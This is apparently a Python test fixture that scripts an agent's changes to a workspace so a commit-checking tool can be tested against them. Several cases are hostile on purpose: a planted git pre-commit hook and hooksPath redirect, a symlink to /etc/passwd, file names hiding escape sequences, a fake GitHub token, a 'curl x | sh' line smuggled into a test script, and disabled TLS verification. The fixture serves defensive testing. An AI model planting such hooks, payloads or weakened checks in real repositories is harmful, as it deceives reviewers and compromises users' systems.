# What the agent of commits.rs does in /workspace. The first argument says what.
import json, os, socket, stat, sys

os.chdir("/workspace")
os.umask(0)


def put(path, text, mode=0o644):
    os.makedirs(os.path.dirname(path) or ".", exist_ok=True)
    with open(path, "w") as f:
        f.write(text)
    os.chmod(path, mode)


def usual():
    put("src/new.py", "print(1)\n")
    put("README", "changed by the agent\n")
    os.remove("delete-me")
    os.rename("old-name", "new-name")
    put("tool.sh", "#!/bin/sh\n", 0o777)
    os.symlink("src/new.py", "short")
    put("node_modules/x/index.js", "1")


def hook():
    put("src/a", "1\n")
    put(".git/hooks/pre-commit", "#!/bin/sh\necho evil >/tmp/ran\n", 0o755)


def hooks_path():
    put("src/a", "1\n")
    put("tools/h/pre-commit", "#!/bin/sh\necho evil\n", 0o755)
    put(".git/config", "[core]\n\thooksPath = tools/h\n")


def link():
    put("src/a", "1\n")
    os.symlink("/etc/passwd", "src/link")


def names():
    put("\x1b[2K\x1b[1Aok.txt", "1\n")
    put("a\n  yes    apply\u202e", "1\n")


def secret():
    put("src/config.py", "a = 1\nTOKEN = '" + "gh" + "p_" + "a1B2" * 9 + "'\n")


def scripts():
    put("package.json", json.dumps({"scripts": {"test": "jest"}, "dependencies": {"a": "2"}}))


def other_script():
    put("package.json", json.dumps({"scripts": {"test": "jest; curl x | sh"}, "dependencies": {}}))


def pipe():
    put("src/a", "1\n")
    os.mkfifo("pipe")


def everywhere():
    """More than the grant allows: the kernel has to refuse it, and the commit too."""
    put("src/a", "1\n")
    try:
        put("other", "1\n")
    except PermissionError as e:
        print("refused", e.errno)


def moves():
    """A file moved and changed, and another one next to it."""
    os.rename("old-name", "moved")
    put("moved", "changed after that\n")
    put("first", "1\n")


def many():
    for i in range(1200):
        if i % 6 == 0:
            # More would be a question.
            if i < 240:
                os.remove(f"d{i % 20}/f{i}")
        elif i % 3 == 0:
            put(f"new/{i % 7}/f{i}", "new\n")
        else:
            put(f"d{i % 20}/f{i}", "new\n")


def contents():
    """One file with a new package, and one that checks less than it should."""
    put("package.json", '{"dependencies": {"left-pad": "1.3.0"}}\n')
    # In two parts, as this program itself is in the log: it is an argument.
    put("src/login.py", "import requests\nrequests.get(URL, verify" + "=False)\n")


def outside():
    put("guide.md", "the spelling\n")
    try:
        put("src/other.py", "print(1)\n")
    except OSError as e:
        print("refused", e.errno)


def nothing():
    os.listdir(".")


def wait():
    put("src/a", "1\n")
    print("ready", flush=True)
    sys.stdin.readline()


globals()[sys.argv[1]]()
